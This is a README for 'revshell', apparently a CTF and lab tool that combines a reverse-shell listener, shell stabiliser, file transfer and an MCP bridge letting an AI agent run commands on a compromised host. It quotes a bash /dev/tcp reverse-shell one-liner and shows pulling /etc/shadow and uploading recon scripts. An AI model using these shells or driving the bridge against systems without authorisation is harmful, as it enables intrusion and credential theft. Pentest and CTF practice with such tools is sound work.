# revshell — reverse shell TUI + MCP bridge

A reverse-shell **listener and interactive shell in one curses TUI** — no `socat`,
no `nc -lvnp`, no shell dying when the webshell times out. It owns its own TCP
listener (pure Python, multi-session), auto-upgrades raw payloads to a stable
detached pty shell, handles file transfer both ways, and exposes the live shell
over a local bridge so another terminal **or an AI agent (via MCP)** can drive it.

Built for CTFs and lab practice (HTB, OSCP-style boxes) where you reconnect to
the same target dozens of times and want the session to survive a flaky foothold.

> ⚠️ **Authorized use only.** This is an offensive-security tool for systems you
> own or are explicitly permitted to test — CTF platforms, your own lab VMs, or
> engagements with written authorization. Using it against systems without
> permission is illegal. The author takes no responsibility for misuse.

## Why it exists

A plain `bash -i >& /dev/tcp/IP/PORT 0>&1` dies the moment the launcher does, has
no pty (so `Ctrl+C` is a literal byte and `su`/`ssh` won't prompt), and gives you
one session. This tool fixes all three:

- **Survives the foothold.** ~0.35 s after a raw payload connects, the TUI
  bootstraps a **detached** (`setsid`) second-stage shell back to a separate
  "stable" port and switches to it. When the webshell times out or the launcher
  is killed, the stable shell keeps running.
- **Real pty when it can get one.** Bootstrap prefers `python3 pty.spawn`, then
  `script` with `--default-signal=INT,QUIT`, falling back honestly and labelling
  each session `pty` / `no pty` so you know whether `Ctrl+C` actually signals.
- **Multi-session.** Every connection is a session; `Ctrl+N` cycles them.
- **File transfer** over a built-in random-token HTTP server, with an automatic
  base64-through-the-shell fallback.
- **Drive it headless.** A local unix-socket bridge lets `./cli` or the **MCP
  server** run commands, jobs, and transfers against the live shell — so an agent
  can do recon while you watch in the TUI.
- **Zero-config LHOST.** Payloads and the HTTP server auto-detect your attack IP —
  `tun0` (the HTB/VPN interface) first, then any tun/tap/wg, then the default
  route — so you never hand-edit an IP between boxes.

## Requirements

- Python 3.8+ (standard library only for the TUI/CLI)
- `tmux` and `socat` for the `./make.sh` one-shot listener
- `mcp` Python package only if you use the MCP server

## Quick start

```sh
./shell srv01                 # start the TUI for a target
# Ctrl+L -> payload + listeners on the shown ports; paste it into the target
# the payload connects, auto-bootstrap switches to a stable pty shell
./cli -s srv01 'id'           # drive it from another terminal
./cli -s srv01 -d /etc/passwd # pull a file into downloads/
./cli -s srv01 -u ./linpeas.sh
```

---

## TUI: `./shell`

```sh
./shell                # default instance, bridge socket .cli.sock
./shell srv01          # named instance: own ports, own bridge (.cli-srv01.sock)
./shell srv01 --no-stable   # disable the detached second-stage shell
./shell srv01 --no-http     # disable the HTTP file server (force base64)
```

The TUI owns the TCP listener itself (pure Python, non-blocking multi-session).
Every accepted connection becomes a session; the newest live one is active.
Run one instance per target; a duplicate `./shell NAME` is refused.

### Ports and the stable shell

- **Payload port** — from `.last_port` (auto-incremented), shown as `:4542`. This
  is what the initial payload (webshell, command injection, …) connects to.
- **Stable port** — a second listener on the next free port, shown as `→ :4543`.

About 0.35 s after a raw payload connects, the TUI sends a bootstrap one-liner
that starts a **detached** shell back to the stable port, then switches to it, so
the original payload dying doesn't kill your session. Stable-port connections are
never bootstrapped again (no recursion).

Bootstrap preference on Linux:

1. `python3` + `pty.spawn` — real pty, `Ctrl+C` cancels, SIGINT/SIGQUIT reset
   before spawning (a backgrounded shell inherits `SIGINT=SIG_IGN`, which
   survives exec and otherwise makes `Ctrl+C` a silent no-op).
2. `env --default-signal=INT,QUIT` + `script -qec "exec bash -i"` — pty, `Ctrl+C`
   cancels.
3. `script` without the signal reset — pty but inherited ignore remains: **no
   pty**, `Ctrl+C` does not cancel.
4. plain `/dev/tcp` + `cat | bash -i` — detached, **no pty**.

The session line shows the state: `#2 stable·pty`, `#2 stable` (no pty), `#1 raw`
(not bootstrapped yet). Windows gets a detached PowerShell second stage (no pty).
All Windows paths are **untested** on a live Windows target.

Keys: `Ctrl+T` bootstraps the active session manually, `Ctrl+S` toggles automatic
stabilisation, `Ctrl+N` cycles sessions.

### Keys

Control mode (`Ctrl+]` returns here from shell mode):

| key | action |
|-----|--------|
| `Ctrl+L` | linux bash payload — fresh ports, listeners up, shell mode |
| `Ctrl+W` | windows powershell payload |
| `Ctrl+P` | change payload port (sessions are dropped) |
| `Ctrl+C` | copy payload to clipboard |
| `Ctrl+R` | check/restore listeners (live sessions are not killed) |
| `Ctrl+D` | download a remote file (HTTP, base64 fallback) |
| `Ctrl+U` | upload a local file (HTTP, base64 fallback) |
| `Ctrl+T` | stabilise the active session now (detached pty shell) |
| `Ctrl+S` | toggle automatic stabilisation |
| `Ctrl+N` | switch to the next session |
| `Ctrl+Q` | quit (listeners and sessions die too) |

Shell mode: full line editing (`←`/`→`/`Home`/`End`, `Backspace`/`Delete`,
`Ctrl+A`/`Ctrl+E`, `Ctrl+W`/`Ctrl+K`), command history (`↑`/`↓`), `Tab`
completion (remote path completion via `compgen` on linux shells, history
fallback), `Enter` to send, `Ctrl+C` → SIGINT to the remote shell (cancels on a
pty session), `Ctrl+L` clears the remote screen, `Ctrl+O` scroll mode, `Ctrl+]`
control mode. Scrollback is 5000 lines; the TUI repaints only on change, so a
mouse selection stays put while the shell is idle.

### Ctrl+C

`Ctrl+C` sends `^C`. It cancels the foreground command only when the remote shell
runs on a pty **and** its SIGINT disposition was reset — which the python3 and
`script` bootstraps do. A plain socket-stdin payload gets a literal byte, nothing
is signalled. `./cli --sigint` reports `(pty)` or `(no pty)` and promises nothing
beyond that.

### File transfer

Primary path is the built-in HTTP file server (status shows `HTTP :<port>`). It
starts on the first transfer and stops when the TUI quits. Each transfer uses a
random token and a fixed direction, so only the expected request is served; any
other GET is a 404.

- **Download** (`Ctrl+D`, `./cli -d <remote>`): the target **pushes** with
  `curl -T` (fallback `wget --post-file`; Windows `Invoke-RestMethod -Method
  Put`). Saved to `downloads/<basename>` with `.1`, `.2` collision suffixes.
- **Upload** (`Ctrl+U`, `./cli -u <local>`): the target **pulls** with `curl -o`
  (fallback `wget -O`; Windows `Invoke-WebRequest`). Lands in `/tmp/` on Linux,
  `C:\Windows\Temp\` on Windows.

If HTTP is disabled, the target's HTTP client fails, or nothing starts within a
7 s grace, the TUI falls back to base64 through the shell. Transfers are bound to
their session, so `Ctrl+N` mid-transfer doesn't lose it. A stalled transfer fails
after 45 s idle; overall budget is 300 s in the TUI, 120 s via `./cli` (`-t`).

### CLI bridge: `./cli`

While the TUI runs it serves a unix socket, so another terminal (or an agent) can
drive the connected shell:

```sh
./cli 'id'                    # one-shot, prints captured output
./cli -t 120 './slow.sh'      # override the 30s capture timeout
./cli -s srv01 'id'           # target the instance named srv01
./cli -l                      # list instances + one status line each
./cli -s srv01 --status       # ports, sessions, pty/stability, transfer state
./cli -s srv01 --sigint       # Ctrl+C (honest about pty)
./cli -s srv01 --stabilize    # launch the detached pty shell now
./cli -a 'find / -name x'     # detached job: prints `ok job=N` right away
./cli --job N                 #   poll later with the job id
./cli -d /etc/shadow          # HTTP download -> downloads/
./cli -u ./tool.exe           # HTTP upload -> /tmp or C:\Windows\Temp
./cli                         # interactive, one command per line, Ctrl+D quits
```

Every command is wrapped in a run-specific `__CLISTART_<token>__` /
`__CLIEND_<token>__` marker pair, so a timed-out command can't leak late output
into the next one. With no reply inside the timeout the caller says so instead of
reporting a false empty success. The bridge is local-only and dies with the TUI.

## One-shot: `./make.sh`

```
./make.sh <win-ps-shell|linux-bash-shell|linux-bash-pty> [port]
```

1. Picks the IP — `tun0` first, then any tun/tap/wg, then the default-route IP.
2. Picks a fresh port (auto-increments `.last_port`) unless one is given.
3. Writes the payload to `payloads/<type>-<port>.txt` and prints it.
4. Starts a tmux session `revshell-<port>` with a raw-tty socat listener.

`linux-bash-pty` is the same detached pty shell the TUI bootstraps, so the
launcher can die without killing the shell and `Ctrl+C` cancels.

## MCP server: `mcp_server.py`

An MCP server (stdio, FastMCP) wrapping the same bridge, so an agent can operate
the shell. Register under `mcp.servers` in your MCP client config (needs the `mcp`
Python package). Tools:

- `exec(command, instance?, timeout?, cwd?)` — run a command, return output.
  Multi-line scripts are base64-wrapped automatically so they travel as one bridge
  line. `cwd` applies before this command and sticks for later execs.
- `set_cwd(path, instance?)` — pin/clear the per-instance working directory.
- `exec_async(command, instance?)` — detached job: returns `ok job=<id>` right
  away for slow recon.
- `job_status(job_id, instance?)` — poll a job through `queued`/`running`/`done`.
- `exec_payload(local_path, command, …)` — upload a file, then run `command` with
  `{file}` replaced by the remote path. One round trip for write→upload→use.
- `exec_download(command, remote_out, …)` — run with output redirected to a file,
  then fetch it via HTTP (for big outputs that would truncate inline).
- `download` / `upload` / `sessions` / `interrupt` / `stabilize` / `cancel` /
  `status` — the rest of the bridge surface.

Calls to one instance are serialised and `ERR busy` is retried. The server guards
against a late/cancelled request tearing down the stdio task group, so one bad
request can't exit the process.

## Project layout

| file | what |
|------|------|
| `shell.py` | the curses TUI, listener, sessions, transfer, bridge server |
| `shell` | tiny launcher for `shell.py` |
| `cli` | unix-socket bridge client |
| `make.sh` | one-shot payload + tmux/socat listener generator |
| `mcp_server.py` | MCP (FastMCP) wrapper over the bridge |

## Status

Linux paths tested end to end against local targets (auto-bootstrap, pty `Ctrl+C`,
foothold-death survival, HTTP + base64 transfer byte-identical, CLI/MCP round
trips, jobs, cwd stickiness). **Windows** payload/bootstrap/transfer paths are
implemented but **untested** on a real Windows target.

## License

MIT — see `LICENSE`. For authorized security testing only.
